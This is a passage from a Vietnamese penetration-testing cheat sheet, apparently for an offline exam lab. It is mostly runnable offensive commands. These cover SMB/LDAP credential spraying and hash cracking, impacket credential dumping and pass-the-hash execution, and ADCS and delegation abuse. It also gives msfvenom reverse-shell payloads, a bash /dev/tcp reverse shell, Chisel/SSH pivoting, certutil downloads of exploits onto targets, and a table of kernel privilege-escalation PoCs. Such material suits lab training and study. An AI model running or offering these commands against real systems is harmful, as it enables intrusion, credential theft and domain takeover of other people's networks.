nxc smb <IP>
nxc smb <IP> -u <USER> -p <PASS>
nxc smb <IP> -u <USER> -p <PASS> --local-auth
nxc smb <IP> -u users.txt -p 'Password123' --continue-on-success
nxc smb <IP> -u <USER> -p <PASS> --shares --users --groups --pass-pol
nxc smb <IP> -u <USER> -p <PASS> -x whoami
nxc smb <IP> -u <USER> -H <NTHASH> -x whoami
nxc winrm <IP> -u <USER> -p <PASS>
nxc rdp <IP> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc ldap <DC> -u <USER> -p <PASS> -M laps
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound -c All --dns-server <DC>
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
nxc ftp <IP> -u <USER> -p <PASS>
nxc ssh <IP> -u <USER> -p <PASS>
nxc mysql <IP> -u root -p ''
nxc mssql <IP> -u sa -p ''
nxc nfs <IP> --shares
```

### hashcat / john

```bash
hashcat -m 1000 ntlm.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 5600 netntlmv2.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 13100 kerb.txt /home/kali/OnThi_2026/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt /home/kali/OnThi_2026/wordlists/rockyou.txt

john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt hashes.txt
zip2john file.zip > zip.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt zip.hash
keepass2john db.kdbx > kp.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt kp.hash
pdf2john file.pdf > pdf.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt pdf.hash
ssh2john id_rsa > ssh.hash && john --wordlist=/home/kali/OnThi_2026/wordlists/rockyou.txt ssh.hash
```

- `hashid <hash>` / `john --list=formats`.
- Online: crackstation.net, hashes.com.

## 3. Windows / AD

### impacket

```bash
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC> -usersfile users.txt -format hashcat -outputfile asrep.txt
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request -outputfile kerb.txt
impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC> -just-dc
impacket-secretsdump -sam sam -system system LOCAL
impacket-psexec <DOMAIN>/<USER>:<PASS>@<IP>
impacket-psexec -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-wmiexec -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-smbexec -hashes :<NTHASH> <DOMAIN>/<USER>@<IP>
impacket-ntlmrelayx -t http://<CA>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
impacket-addcomputer <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -computer-name 'EVIL$' -computer-pass 'Pass123!'
impacket-rbcd -delegate-from 'EVIL$' -delegate-to '<TARGET>$' -action write -dc-ip <DC> <DOMAIN>/<USER>:<PASS>
impacket-getST -spn cifs/<TARGET>.<DOMAIN> -impersonate administrator -dc-ip <DC> <DOMAIN>/'EVIL$':'Pass123!'
impacket-getTGT <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-findDelegation <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-Get-GPPPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-GetLAPSPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-dacledit -action write -rights FullControl -principal <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-owneredit -action write -new-owner <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
impacket-changepasswd <DOMAIN>/<VICTIM>:<NEWPASS>@<DC> -newpass <NEWPASS>
impacket-mssqlclient <DOMAIN>/<USER>:<PASS>@<IP> -windows-auth
impacket-smbserver share /home/kali/OnThi_2026/tools -smb2support
```

### certipy-ad

```bash
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -enabled -stdout
certipy-ad req -u <USER>@<DOMAIN> -p <PASS> -ca <CA> -template <TEMPLATE> -upn administrator@<DOMAIN> -dc-ip <DC>
certipy-ad auth -pfx administrator.pfx -dc-ip <DC>
certipy-ad shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC>
certipy-ad shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC>
```

### bloodhound-python / ldapsearch / rpcclient / smbclient / enum4linux

```bash
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
ldapsearch -x -H ldap://<DC> -D "user@domain" -w 'pass' -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName memberOf
rpcclient -U '' -N <IP> -c 'enumdomusers; enumdomgroups; querydominfo'
rpcclient -U 'user%pass' <IP> -c 'enumdomusers; enumdomgroups; querydispinfo'
smbclient -L //<IP> -N
smbclient //<IP>/share -N -c 'recurse ON; prompt OFF; mget *'
smbmap -H <IP> -R
enum4linux -a <IP>
```

### Windows remote

```bash
evil-winrm -i <IP> -u <USER> -p <PASS>
evil-winrm -i <IP> -u <USER> -H <NTHASH>
xfreerdp3 /v:<IP> /u:<USER> /p:<PASS> /cert:ignore +clipboard
xfreerdp3 /v:<IP> /u:<USER> /p:<PASS> /drive:kali,/home/kali/OnThi_2026
vncviewer <IP>::5900
```

## 4. Tunnel / Pivot

### Ligolo-ng

```bash
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601
# agent
./agent-linux -connect <KALI>:11601 -ignore-cert -retry &
# ligolo console
session
1
ifconfig
start
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
# Kali route
sudo ip route add 10.10.10.0/24 dev ligolo
```

### Chisel

```bash
chisel server -p 8000 --reverse --socks5
chisel client <KALI>:8000 R:socks
chisel client <KALI>:8000 R:4445:<TARGET>:445
```

### SSH / sshpass / sshuttle

```bash
source /home/kali/OnThi_2026/env.sh
ssh -L 127.0.0.1:445:<TARGET>:445 user@<PIVOT> -N -f
ssh -R 4444:127.0.0.1:4444 user@<PIVOT> -N -f
ssh -D 1080 -N -f user@<PIVOT>
ssh -J user1@<PIVOT1> -D 1080 -N -f user2@<PIVOT2>
ssh -o ProxyCommand="ssh -W %h:%p user1@<PIVOT1>" -D 1081 -N -f user2@<PIVOT2>
sshpass -p 'pass' ssh -o StrictHostKeyChecking=no user@<PIVOT>
sudo sshuttle -r user@<PIVOT> 10.10.10.0/24
```

### socat / netsh

```bash
socat TCP-LISTEN:4444,fork TCP:<KALI>:4444 &
socat TCP-LISTEN:445,fork TCP:<TARGET>:445 &
socat TCP-LISTEN:11601,fork TCP:<KALI>:11601 &
```

```cmd
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=<KALI> connectport=4444
netsh interface portproxy show all
```

### proxychains

```bash
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF
proxychains4 -q nmap -sT -Pn -p- <IP>
proxychains4 -q nxc smb <IP> -u user -p pass
proxychains4 -q evil-winrm -i <IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<IP> /u:user /p:pass /cert:ignore
```

## 5. Payload / Build

### msfvenom / msfconsole

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o evil.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o evil
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f msi -o evil.msi
msfconsole -q
msf > use exploit/multi/handler
msf > set payload windows/x64/shell_reverse_tcp
msf > set LHOST <LHOST>
msf > set LPORT <LPORT>
msf > run
```

### gcc / mingw

```bash
gcc -O0 -Wall -o exp exp.c -lutil
gcc -static -o exp exp.c
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c evil.def -lws2_32
x86_64-w64-mingw32-gcc -o evil.exe evil.c -lws2_32
x86_64-w64-mingw32-objdump -p original.dll | grep -A30 "Export Table"
```

## 6. Khác

### exiftool / binwalk / strings / 7z / unzip

```bash
exiftool file.pdf
exiftool file.jpg
binwalk file.bin
strings -n 8 file | head -100
7z x file.7z
unzip file.zip
unzip -l file.zip
```

### adb / kdbx / faketime / steghide

```bash
adb devices
adb connect <IP>:5555
adb shell
```

```bash
python3 /home/kali/OnThi_2026/tools/bin/kdbx_dump.py db.kdbx '<password>'
```

```bash
# Kerberos time skew: chạy tool với giờ lệch
faketime '+1 hour' nxc smb <DC> -u user -p pass
faketime '-10 minutes' certipy-ad find -u user@domain -p pass -dc-ip <DC>
```

```bash
steghide extract -sf image.jpg
steghide info image.jpg
```

### Check nhanh

```bash
/home/kali/OnThi_2026/check_env.sh
```

## 7. Lệnh kiểm tra nhanh tất cả tool

```bash
source /home/kali/OnThi_2026/env.sh
for t in nmap nxc impacket-ntlmrelayx impacket-secretsdump impacket-psexec certipy-ad bloodhound-python evil-winrm proxychains4 socat hydra gobuster ffuf feroxbuster wpscan sqlmap smbclient rpcclient ldapsearch msfvenom msfconsole gcc x86_64-w64-mingw32-gcc searchsploit john hashcat sshpass sshuttle adb; do
  command -v $t >/dev/null 2>&1 && echo "OK $t" || echo "MISS $t"
done
```

## 8. Lưu ý

- `nmap` qua proxychains: `-sT -Pn`, không `-sS`, không UDP.
- `nxc` qua tunnel: dùng `proxychains4 -q nxc ...` hoặc route Ligolo.
- `certipy`/`impacket` qua tunnel: luôn `-dc-ip <DC>` và `--dns-server`/`-ns` nếu cần.
- `sshpass` chỉ dùng khi không có key; cẩn thận lộ mật khẩu trong lịch sử shell.
- `msfvenom`/DLL: kiểm tra kiến trúc (`file evil.dll` -> PE32+ x86-64).


---
# FILE: 16_CHISEL_VA_SSH_DYNAMIC.md
---

# 16. CHISEL & SSH DYNAMIC PORT FORWARDING

> Mục tiêu: sau khi có shell/pivot, dựng SOCKS proxy hoặc forward port để:
> - Kali truy cập subnet nội bộ (nmap, nxc, impacket, certipy, bloodhound...).
> - Kali nhận reverse shell từ target qua pivot.
> - Kali truy cập AD (LDAP/Kerberos/SMB/RDP/WinRM/ADCS).
>
> Tool đã có sẵn:
> - `/home/kali/OnThi_2026/tools/chisel/chisel` (Linux)
> - `/home/kali/OnThi_2026/tools/chisel/chisel.exe` (Windows)
> - `source /home/kali/OnThi_2026/env.sh` -> `chisel` trong PATH.

## 1. Cài đặt / kiểm tra Chisel

### 1.1 Kiểm tra bản đã có

```bash
source /home/kali/OnThi_2026/env.sh
which chisel
chisel --version
chisel server --help | head -20
chisel client --help | head -30
```

### 1.2 Nếu cần tải lại

```bash
# Linux amd64
curl -fsSL -o /tmp/chisel.gz https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_linux_amd64.gz
gunzip -f /tmp/chisel.gz
chmod +x /tmp/chisel
sudo mv /tmp/chisel /usr/local/bin/chisel   # nếu có quyền

# Windows amd64
curl -fsSL -o /tmp/chisel.zip https://github.com/jpillora/chisel/releases/download/v1.13.1/chisel_1.13.1_windows_amd64.zip
unzip -o /tmp/chisel.zip -d /tmp/chiselwin
# file: /tmp/chiselwin/chisel.exe
```

### 1.3 Chuyển Chisel sang target

```bash
# Kali phục vụ file
cd /home/kali/OnThi_2026/tools/chisel
python3 -m http.server 8000

# Linux target
wget http://<KALI>:8000/chisel -O /tmp/chisel
chmod +x /tmp/chisel
/tmp/chisel --version

# Windows target
certutil -urlcache -split -f http://<KALI>:8000/chisel.exe C:\Windows\Temp\chisel.exe
C:\Windows\Temp\chisel.exe --version

# Qua evil-winrm
upload /home/kali/OnThi_2026/tools/chisel/chisel.exe C:\Windows\Temp\chisel.exe
```

## 2. Chisel hoạt động thế nào?

- **Server** chạy trên Kali.
- **Client** chạy trên pivot (Linux/Windows).
- Client tạo kết nối HTTP/WebSocket ra server.
- Hai kiểu tunnel:
  1. **Remote (`R:...`)** - server (Kali) mở listener, traffic đi qua client ra target. Dùng cho **SOCKS** (`R:socks`) và **reverse port forward**.
  2. **Local (không có `R:`)** - client mở listener, traffic đi về server. Dùng cho **reverse shell listener trên pivot** (client nghe, chuyển về Kali).

> Chisel server cần `--reverse` nếu client dùng remote bắt đầu bằng `R:`.
> Server cần `--socks5` nếu muốn dùng `R:socks`.

## 3. Chisel - Reverse SOCKS (khuyến nghị cho subnet)

### 3.1 Khởi động

```bash
# Kali
source /home/kali/OnThi_2026/env.sh
chisel server -p 8000 --reverse --socks5
```

```bash
# Pivot Linux
wget http://<KALI>:8000/chisel -O /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel client <KALI>:8000 R:socks

# Pivot Windows
C:\Windows\Temp\chisel.exe client <KALI>:8000 R:socks
```

Kali sẽ mở SOCKS5 tại `127.0.0.1:1080` (mặc định).

### 3.2 Kiểm tra

```bash
ss -tlnp | grep 1080
# hoặc
nc -zv 127.0.0.1 1080
```

### 3.3 Cấu hình proxychains

```bash
sudo tee /etc/proxychains4.conf >/dev/null <<'EOF'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
EOF
```

### 3.4 Dùng

```bash
proxychains4 -q nmap -sT -Pn -p 22,80,445,3389,5985 <INTERNAL_IP>
proxychains4 -q nxc smb <INTERNAL_IP> -u <USER> -p <PASS>
proxychains4 -q nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers
proxychains4 -q impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC>
proxychains4 -q certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable
proxychains4 -q bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
proxychains4 -q evil-winrm -i <WIN_IP> -u <USER> -p <PASS>
proxychains4 -q xfreerdp3 /v:<WIN_IP> /u:<USER> /p:<PASS> /cert:ignore +clipboard
```

**Lưu ý:** `nmap` qua proxychains chỉ dùng `-sT -Pn`, không `-sS`, không UDP.

## 4. Chisel - Forward 1 port

### 4.1 Kali -> target qua pivot (reverse port forward)

```bash
# Kali server
chisel server -p 8000 --reverse

# Pivot
chisel client <KALI>:8000 R:4445:<TARGET>:445
```

Kết quả: `Kali:4445` -> `TARGET:445`.

Ví dụ:

```bash
# SMB tới DC
chisel client <KALI>:8000 R:4445:<DC_IP>:445
nxc smb 127.0.0.1 -u user -p pass
# hoặc smbclient -L //127.0.0.1 -p 4445

# RDP
chisel client <KALI>:8000 R:3389:<WIN_IP>:3389
xfreerdp3 /v:127.0.0.1:3389 /u:user /p:pass /cert:ignore

# Web nội bộ
chisel client <KALI>:8000 R:8080:<WEB_IP>:80
curl http://127.0.0.1:8080/
```

### 4.2 Nhiều port cùng lúc

```bash
chisel client <KALI>:8000 \
  R:4445:<DC_IP>:445 \
  R:4389:<DC_IP>:389 \
  R:4088:<DC_IP>:88 \
  R:3389:<WIN_IP>:3389 \
  R:5985:<WIN_IP>:5985
```

### 4.3 Client local forward (pivot nghe -> Kali)

```bash
# Pivot nghe 0.0.0.0:4444, chuyển về Kali 127.0.0.1:4444
chisel client <KALI>:8000 0.0.0.0:4444:127.0.0.1:4444
```

Dùng cho reverse shell: target gọi về `<PIVOT_IP>:4444` -> Chisel -> Kali `127.0.0.1:4444` (nc listener).

## 5. Chisel - Reverse shell qua pivot

### 5.1 Cách 1: listener trên pivot (client local forward)

```bash
# Kali: nc listener
nc -lvnp 4444

# Kali: chisel server
chisel server -p 8000

# Pivot: mở 0.0.0.0:4444 -> Kali:4444
chisel client <KALI>:8000 0.0.0.0:4444:127.0.0.1:4444

# Target: gọi về pivot
bash -c 'bash -i >& /dev/tcp/<PIVOT_IP>/4444 0>&1'
```

### 5.2 Cách 2: dùng Ligolo listener (nếu có Ligolo)

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
```

Target gọi về `<PIVOT_IP>:4444`.

### 5.3 Cách 3: SSH -R (nếu có SSH)

```bash
# Kali
ssh -R 0.0.0.0:4444:127.0.0.1:4444 user@<PIVOT> -N -f
# nếu GatewayPorts tắt, trên pivot:
socat TCP-LISTEN:4444,fork TCP:127.0.0.1:4444 &
```

## 6. Chisel - Auth, TLS, fingerprint

### 6.1 Auth đơn giản

```bash
# Kali
chisel server -p 8000 --reverse --socks5 --auth user:pass

# Pivot
chisel client --auth user:pass <KALI>:8000 R:socks
```

### 6.2 TLS

```bash
# Kali (tự tạo cert hoặc dùng cert có sẵn)
chisel server -p 8000 --reverse --socks5 --tls-key key.pem --tls-cert cert.pem

# Pivot
chisel client https://<KALI>:8000 R:socks
```

### 6.3 Fingerprint (chống MITM)

```bash
# Kali: server in ra fingerprint khi khởi động
chisel server -p 8000 --reverse --socks5

# Pivot
chisel client --fingerprint <FINGERPRINT> <KALI>:8000 R:socks
```

## 7. Chisel - Chạy nền & log

```bash
# Linux
nohup /tmp/chisel client <KALI>:8000 R:socks >/tmp/chisel.log 2>&1 &

# Windows (cmd)
start /b C:\Windows\Temp\chisel.exe client <KALI>:8000 R:socks

# PowerShell
Start-Process -FilePath C:\Windows\Temp\chisel.exe -ArgumentList 'client','<KALI>:8000','R:socks' -WindowStyle Hidden
```

Kiểm tra:

```bash
ps aux | grep chisel
ss -tlnp | grep -E '1080|8000'
```

## 8. SSH Dynamic Port Forwarding (`ssh -D`)

### 8.1 Cài đặt / chuẩn bị

SSH client có sẵn trên Kali (`/usr/bin/ssh`). `sshpass` có tại `tools/bin`:

```bash
source /home/kali/OnThi_2026/env.sh
which ssh sshpass
ssh -V
```

### 8.2 Một lớp

```bash
ssh -D 1080 -N -f user@<PIVOT>
# có key
ssh -i /home/kali/id_rsa -D 1080 -N -f user@<PIVOT>
# có mật khẩu
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -D 1080 -N -f user@<PIVOT>
```

Kiểm tra:

```bash
ss -tlnp | grep 1080
```

### 8.3 Hai lớp (SOCKS chain)

```bash
# Lớp 1
ssh -D 1080 -N -f user1@<PIVOT1>

# Lớp 2: qua pivot1, mở SOCKS 1081
ssh -o ProxyCommand="ssh -W %h:%p user1@<PIVOT1>" -D 1081 -N -f user2@<PIVOT2>

# Nếu dùng sshpass:
sshpass -p 'pass2' ssh -o StrictHostKeyChecking=no \
  -o ProxyCommand="sshpass -p 'pass1' ssh -o StrictHostKeyChecking=no -W %h:%p user1@<PIVOT1>" \
  -D 1081 -N -f user2@<PIVOT2>
```

`/etc/proxychains4.conf`:

```
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
socks5 127.0.0.1 1081
```

### 8.4 ProxyJump (`-J`)

```bash
ssh -J user1@<PIVOT1> user2@<PIVOT2>
ssh -J user1@<PIVOT1> -D 1080 -N -f user2@<PIVOT2>
scp -J user1@<PIVOT1> file user2@<PIVOT2>:/tmp/
```

### 8.5 SSH config cho nhiều pivot

`~/.ssh/config`:

```
Host pivot1
    HostName 192.168.88.132
    User user1
    IdentityFile ~/.ssh/id_rsa
    StrictHostKeyChecking no
    UserKnownHostsFile /dev/null

Host pivot2
    HostName 10.10.10.20
    User user2
    ProxyJump pivot1
    StrictHostKeyChecking no
    UserKnownHostsFile /dev/null

Host dc
    HostName 10.10.20.10
    User user
    ProxyJump pivot2
```

Dùng:

```bash
ssh -D 1080 -N -f pivot2
ssh -L 445:dc:445 -N -f pivot2
```

### 8.6 Tuỳ chọn hữu ích

```bash
ssh -D 1080 -N -f \
  -o ExitOnForwardFailure=yes \
  -o ServerAliveInterval=30 \
  -o ServerAliveCountMax=3 \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  user@<PIVOT>
```

- `ExitOnForwardFailure=yes`: thoát nếu không mở được port.
- `ServerAliveInterval`: giữ kết nối.
- `-N`: không mở shell.
- `-f`: chạy nền.
- `-g`: cho phép máy khác dùng SOCKS (cẩn thận).
- `-D 0.0.0.0:1080`: bind ra mọi interface (cẩn thận).

### 8.7 Dùng SOCKS với tool

```bash
# proxychains
proxychains4 -q nmap -sT -Pn -p- <TARGET>
proxychains4 -q nxc smb <TARGET> -u user -p pass
proxychains4 -q certipy-ad find -u user@domain -p pass -dc-ip <DC> -vulnerable
proxychains4 -q evil-winrm -i <WIN_IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<WIN_IP> /u:user /p:pass /cert:ignore

# curl
curl --socks5-hostname 127.0.0.1:1080 http://<TARGET>/
# Firefox: Settings -> Network -> SOCKS5 127.0.0.1:1080 + Proxy DNS
```

### 8.8 SSH -D qua Chisel (khi SSH không tới trực tiếp)

```bash
# Pivot: chisel client -> Kali:8000 0.0.0.0:2222:127.0.0.1:22
# hoặc Chisel forward SSH port
chisel client <KALI>:8000 R:2222:<TARGET>:22
# Kali:
ssh -p 2222 user@127.0.0.1 -D 1080 -N -f
```

## 9. Chisel vs SSH -D vs Ligolo

| Tiêu chí | Chisel | SSH -D | Ligolo-ng |
|---|---|---|---|
| Cần SSH trên pivot | Không | Có | Không |
| Chạy trên Windows pivot | Có (`chisel.exe`) | Cần OpenSSH/plink | Có (`agent.exe`) |
| Toàn subnet (không proxychains) | Không (SOCKS) | Không (SOCKS) | **Có (tun)** |
| SOCKS5 | Có (`R:socks`) | Có (`-D`) | Có (`listener` + socks?) |
| Reverse shell listener | Có (client local forward) | Có (`-R`) | Có (`listener_add`) |
| UDP | Có (`udpsocks`) | Hạn chế | Có |
| Dễ dùng | Trung bình | Dễ | Trung bình |
| Khuyến nghị | Khi không có SSH | Khi có SSH | Khi muốn scan toàn subnet |

## 10. Lỗi thường gặp

| Lỗi | Nguyên nhân / cách xử lý |
|---|---|
| `connection refused` khi client kết nối server | Server chưa chạy, sai IP/port, firewall |
| `R:socks` không mở | Server thiếu `--reverse` hoặc `--socks5` |
| `chisel: address already in use` | Port 1080/8000 đang dùng; đổi port |
| `ssh: connect to host ...` | Sai IP/port/user; kiểm tra `ssh -v` |
| `channel 2: open failed: administratively prohibited` | `AllowTcpForwarding no` trên sshd pivot |
| `-R 0.0.0.0` không bind | `GatewayPorts no`; dùng socat hoặc Ligolo |
| `proxychains` không kết nối | SOCKS port sai, thiếu `strict_chain`, `proxy_dns` |
| `nmap` qua proxychains lỗi | Dùng `-sT -Pn`, không `-sS`/UDP |
| DNS không phân giải qua SOCKS | Bật `proxy_dns`; dùng `--socks5-hostname`; thêm `/etc/hosts` |
| Reverse shell không về | Kiểm tra listener, `LHOST` = IP pivot/tun, Chisel local forward |
| Kerberos lỗi | Đồng bộ giờ (`ntpdate`/`faketime`), `-dc-ip`, `/etc/hosts` |

## 11. Quick card

```bash
# Chisel reverse SOCKS
chisel server -p 8000 --reverse --socks5
chisel client <KALI>:8000 R:socks
# -> socks5 127.0.0.1:1080

# Chisel forward port
chisel server -p 8000 --reverse
chisel client <KALI>:8000 R:4445:<TARGET>:445
# -> 127.0.0.1:4445 -> TARGET:445

# Chisel reverse shell listener
chisel server -p 8000
chisel client <KALI>:8000 0.0.0.0:4444:127.0.0.1:4444
# -> target gọi PIVOT:4444 -> Kali:4444

# SSH -D
ssh -D 1080 -N -f user@<PIVOT>
# -> proxychains: socks5 127.0.0.1 1080

# SSH -D 2 lớp
ssh -D 1080 -N -f user1@<PIVOT1>
ssh -o ProxyCommand="ssh -W %h:%p user1@<PIVOT1>" -D 1081 -N -f user2@<PIVOT2>
# -> proxychains: socks5 1080 + socks5 1081
```


---
# FILE: 17_POC_TUNING_VA_CHAY_OFFLINE.md
---

# 17. CHẠY POC OFFLINE & TINH CHỈNH THAM SỐ

> Bối cảnh: phòng thi là mạng riêng, mục tiêu nội bộ, **không có Internet**.
> Mọi PoC/tool đã được tải sẵn trên Kali tại `/home/kali/OnThi_2026`.
> Tài liệu này hướng dẫn: chuyển file, sửa tham số, chạy PoC, kiểm tra kết quả.

## 1. Nguyên tắc offline

1. **Kali là kho PoC/tool**: không cần Internet; `source /home/kali/OnThi_2026/env.sh`.
2. **Target không tải được từ Internet**: phải đẩy file từ Kali sang target (HTTP/SMB/base64/upload).
3. **Target Linux có gcc**: ưu tiên upload source `.c` rồi compile tại chỗ nếu binary không tương thích.
4. **Target Windows**: ưu tiên prebuilt `.exe/.dll`; nếu chỉ có source, dùng PowerShell/C# hoặc mingw (C).
5. **PoC chạy trên Kali** (web/AD/Python) chỉ cần trỏ tới IP nội bộ; nếu qua pivot dùng `proxychains`/Ligolo.
6. **Listener/reverse shell**: đặt `LHOST` = IP mà target nhìn thấy (Kali, IP tun Ligolo, hoặc IP pivot).

## 2. Chuẩn bị Kali

```bash
source /home/kali/OnThi_2026/env.sh
cd /home/kali/OnThi_2026
./check_env.sh
cp vars.example.sh vars.sh
nano vars.sh        # sửa IP range/domain/user/pass thực tế
source vars.sh
```

Kiểm tra dependency offline:

```bash
python3 - <<'EOF'
for m in ['requests','cryptography','Crypto','ldap3','impacket','dns','asn1crypto','jwt','pykeepass','psutil','colorama','bs4','lxml','yaml','paramiko']:
    try: __import__(m); print('OK', m)
    except Exception as e: print('MISS', m, e)
EOF
java -version
node --version 2>/dev/null || true
nuclei -version
```

- `nuclei-templates` đã có tại `/home/kali/nuclei-templates` (14.000+ template).
- `ysoserial-all.jar` tại `/home/kali/OnThi_2026/tools/web/ysoserial-all.jar`.
- Java 25 có sẵn; nếu PoC Java cần `--add-opens`, dùng như hướng dẫn repo.

## 3. Chuyển file Kali -> target (không Internet)

### 3.1 HTTP server trên Kali

```bash
cd /home/kali/OnThi_2026
python3 -m http.server 8000 --bind 0.0.0.0
# hoặc
./scripts/serve.sh 8000
```

Target Linux:

```bash
wget http://<KALI>:8000/PoC/dirtyfrag/exp.c -O /tmp/exp.c
curl -s http://<KALI>:8000/PoC/copy-fail-c/exploit -o /tmp/exploit && chmod +x /tmp/exploit
```

Target Windows:

```cmd
certutil -urlcache -split -f http://<KALI>:8000/PoC/RoguePlanet/RoguePlanet.exe C:\Windows\Temp\RoguePlanet.exe
powershell -c "iwr http://<KALI>:8000/PoC/CVE-2026-50343-InstallService-EoP/exploit.ps1 -OutFile C:\Windows\Temp\exploit.ps1"
```

### 3.2 Nếu target không gọi được Kali

- Ligolo: `listener_add --addr 0.0.0.0:8000 --to 127.0.0.1:8000 --tcp`; target gọi `http://<PIVOT_IP>:8000/...`.
- Chisel: `chisel client <KALI>:8000 0.0.0.0:8000:127.0.0.1:8000` (client local forward).
- SSH: `ssh -R 0.0.0.0:8000:127.0.0.1:8000 user@pivot -N -f`.
- socat: `socat TCP-LISTEN:8000,fork TCP:<KALI>:8000 &`.

### 3.3 SMB share (Windows)

```bash
impacket-smbserver share /home/kali/OnThi_2026/PoC -smb2support
```

```cmd
copy \\<KALI>\share\RoguePlanet\RoguePlanet.exe C:\Windows\Temp\RoguePlanet.exe
```

### 3.4 evil-winrm upload

```text
upload /home/kali/OnThi_2026/PoC/RoguePlanet/RoguePlanet.exe C:\Windows\Temp\RoguePlanet.exe
upload /home/kali/OnThi_2026/PoC/CVE-2026-50343-InstallService-EoP/isp_exploit.dll C:\Users\Public\isp_exploit.dll
```

### 3.5 Base64 (khi chỉ có shell, không có HTTP/SMB)

```bash
# Kali: encode
base64 -w0 /home/kali/OnThi_2026/PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py > /tmp/cf.b64
cat /tmp/cf.b64
```

Target Linux:

```bash
echo '<BASE64>' | base64 -d > /tmp/cf.py
python3 /tmp/cf.py
```

Target Windows:

```powershell
[IO.File]::WriteAllBytes('C:\Windows\Temp\file.exe', [Convert]::FromBase64String('<BASE64>'))
```

## 4. Bảng tinh chỉnh PoC trọng tâm

### 4.1 Linux kernel LPE

| PoC | Chạy ở đâu | Sửa gì | Lệnh mẫu |
|---|---|---|---|
| CopyFail Python (`PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py`) | Target Linux | Hardcode `/usr/bin/su` + `su`; không cần IP | `python3 /tmp/copy_fail_exp.py` |
| CopyFail C (`PoC/copy-fail-c/exploit`) | Target Linux | Binary static đã build; target cần x86_64 | `chmod +x /tmp/exploit; /tmp/exploit` |
| DirtyFrag (`PoC/dirtyfrag/exp.c`) | Target Linux | Compile tại chỗ; hardcode `/usr/bin/su` | `gcc -O0 -Wall -o exp exp.c -lutil && ./exp` |
| Fragnesia Python (`PoC/linux-lpe-2026/pocs/CVE-2026-46300-fragnesia/CVE-2026-46300.py`) | Target Linux | Hardcode `/usr/bin/su` | `python3 CVE-2026-46300.py` |
| Fragnesia C (`PoC/v12-security-pocs/fragnesia/fragnesia.c`) | Target Linux | Compile; hardcode `/usr/bin/su` | `gcc -O2 -w fragnesia.c -o exp && ./exp; /usr/bin/su` |
| DirtyClone (`PoC/CVE-2026-43503/CVE-2026-43503.c`) | Target Linux | Compile; hardcode `/usr/bin/su` | `gcc -O2 -o dc CVE-2026-43503.c && ./dc` |
